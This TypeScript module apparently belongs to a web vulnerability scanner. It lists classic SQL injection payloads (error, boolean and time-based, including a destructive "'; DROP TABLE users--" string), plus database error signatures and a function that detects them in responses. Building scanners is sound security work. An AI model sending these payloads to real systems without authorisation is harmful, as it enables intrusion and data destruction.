/* eslint-disable @typescript-eslint/no-explicit-any */

export interface SqliPayload {
  label: string;
  value: string;
  technique: 'error' | 'boolean' | 'time';
}

export interface SqliFinding {
  url: string;
  parameter: string;
  method: string;
  payload: string;
  technique: string;
  evidence: string;
  severity: 'High' | 'Medium' | 'Low';
  responseTime?: number;
}

export interface SqliScanResult {
  targetUrl: string;
  scannedAt: string;
  totalTests: number;
  findings: SqliFinding[];
}

// Classic SQLi payloads by technique
export const SQLI_PAYLOADS: SqliPayload[] = [
  // Error-based
  { label: "Single quote", value: "'", technique: 'error' },
  { label: "Double quote", value: '"', technique: 'error' },
  { label: "OR 1=1 comment", value: "' OR '1'='1", technique: 'error' },
  { label: "OR 1=1 dash comment", value: "' OR 1=1--", technique: 'error' },
  { label: "Stacked queries", value: "'; DROP TABLE users--", technique: 'error' },
  { label: "UNION select probe", value: "' UNION SELECT NULL--", technique: 'error' },
  { label: "Parenthesis escape", value: "') OR ('1'='1", technique: 'error' },
  { label: "Comment escape", value: "/**/OR/**/1=1", technique: 'error' },

  // Boolean-based
  { label: "AND true", value: "' AND '1'='1", technique: 'boolean' },
  { label: "AND false", value: "' AND '1'='2", technique: 'boolean' },
  { label: "AND 1=1", value: "1 AND 1=1", technique: 'boolean' },
  { label: "AND 1=2", value: "1 AND 1=2", technique: 'boolean' },

  // Time-based (MySQL/MSSQL)
  { label: "MySQL sleep(5)", value: "' OR SLEEP(5)--", technique: 'time' },
  { label: "MSSQL waitfor delay", value: "'; WAITFOR DELAY '0:0:5'--", technique: 'time' },
  { label: "PostgreSQL pg_sleep", value: "'; SELECT pg_sleep(5)--", technique: 'time' },
];

// SQL error signatures to detect in responses
export const SQL_ERROR_SIGNATURES = [
  "sql syntax",
  "mysql_fetch",
  "ora-",
  "sqlite_",
  "pg_query",
  "sqlstate",
  "unclosed quotation mark",
  "quoted string not properly terminated",
  "syntax error",
  "microsoft sql server",
  "warning: mysql",
  "valid mysql result",
  "postgresql error",
  "division by zero",
  "supplied argument is not a valid mysql",
  "column count doesn't match value count",
  "unexpected end of sql command",
  "unterminated string literal",
  "you have an error in your sql",
  "invalid sql statement",
  "db2 sql error",
  "odbc sql server driver",
  "jdbc exception",
  "sqlexception",
  "sqlsyntaxerrorexception",
];

export function detectSqlError(body: string): string | null {
  const lower = body.toLowerCase();
  for (const sig of SQL_ERROR_SIGNATURES) {
    if (lower.includes(sig)) {
      // Extract snippet around the match
      const idx = lower.indexOf(sig);
      const snippet = body.substring(Math.max(0, idx - 20), Math.min(body.length, idx + 80)).replace(/\s+/g, ' ').trim();
      return snippet;
    }
  }
  return null;
}
